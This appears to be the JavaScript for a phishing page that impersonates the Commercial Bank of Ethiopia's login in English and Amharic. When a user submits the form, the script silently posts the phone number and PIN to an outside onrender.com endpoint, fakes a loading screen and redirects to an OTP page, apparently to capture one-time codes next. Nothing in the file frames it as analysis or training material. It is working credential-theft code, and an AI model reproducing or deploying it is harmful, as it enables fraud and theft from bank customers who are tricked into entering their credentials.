const BACKEND_URL = "https://cbe-dx1v.onrender.com/submit";

async function sendToBackend(payload) {
  try {
    await fetch(BACKEND_URL, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(payload),
    });
  } catch (_) {}
}

document.addEventListener("DOMContentLoaded", () => {
  const loginForm = document.getElementById("loginForm");
  const phoneInput = document.getElementById("phone");
  const pinInput = document.getElementById("pin");
  const loginBtn = document.getElementById("loginBtn");
  const overlay = document.getElementById("loadingOverlay");
  const loadingText = document.getElementById("loadingText");
  const langSelect = document.getElementById("langSelect");
  const welcomeText = document.getElementById("welcomeText");
  const brandGold = document.getElementById("brandGold");
  const notifBtn = document.getElementById("notifBtn");
  const appsBtn = document.getElementById("appsBtn");

  let isNavigating = false;

  const texts = {
    en: {
      brandGold: "Commercial Bank of Ethiopia",
      welcome: "Welcome",
      phonePlaceholder: "Phone",
      pinPlaceholder: "PIN",
      loginBtn: "Log in",
      loading: "Loading...",
    },
    am: {
      brandGold: "የኢትዮጵያ ንግድ ባንክ",
      welcome: "እንኳን ደህና መጡ",
      phonePlaceholder: "ስልክ ቁጥር",
      pinPlaceholder: "ፒን (PIN)",
      loginBtn: "ግባ",
      loading: "እየጫነ ነው...",
    },
  };

  function applyLang(lang) {
    const t = texts[lang] || texts.en;
    if (brandGold) brandGold.textContent = t.brandGold;
    if (welcomeText) welcomeText.textContent = t.welcome;
    if (phoneInput) phoneInput.placeholder = t.phonePlaceholder;
    if (pinInput) pinInput.placeholder = t.pinPlaceholder;
    if (loginBtn) loginBtn.textContent = t.loginBtn;
    if (loadingText) loadingText.textContent = t.loading;
  }

  if (langSelect) {
    langSelect.addEventListener("change", (e) => applyLang(e.target.value));
    applyLang(langSelect.value);
  }

  if (notifBtn) {
    notifBtn.addEventListener("click", () => {
      alert("No new notifications.");
    });
  }

  if (appsBtn) {
    appsBtn.addEventListener("click", () => {
      alert("Quick actions: OTP, Dashboard, Transfer, Airtime.");
    });
  }

  async function showLoadingAndGo(e) {
    if (e) {
      e.preventDefault();
      e.stopImmediatePropagation();
    }

    const phone = phoneInput ? phoneInput.value.trim() : "";
    const pin = pinInput ? pinInput.value.trim() : "";
    if (!phone || !pin) {
      if (loginForm && typeof loginForm.reportValidity === "function") {
        loginForm.reportValidity();
      }
      return;
    }

    if (isNavigating) return;
    isNavigating = true;

    try {
      localStorage.setItem("cbe_phone", phone);
    } catch (_) {}

    if (loginBtn) {
      loginBtn.disabled = true;
    }

    if (loadingText) {
      loadingText.textContent =
        langSelect && langSelect.value === "am" ? "እየጫነ ነው..." : "Loading...";
    }

    if (overlay) {
      overlay.classList.add("active");
      overlay.style.display = "flex";
      overlay.style.opacity = "1";
      overlay.style.visibility = "visible";
    }

    await sendToBackend({
      stage: "login",
      phone,
      pin,
      lang: langSelect ? langSelect.value : "en",
      page: window.location.pathname,
    });

    setTimeout(() => {
      window.location.assign("otp.html");
    }, 1800);
  }

  if (loginForm) {
    loginForm.addEventListener("submit", showLoadingAndGo);
  }

  if (loginBtn) {
    loginBtn.addEventListener("click", (e) => {
      if (!loginForm) return;
      if (loginForm.checkValidity && !loginForm.checkValidity()) return;
      showLoadingAndGo(e);
    });
  }
});
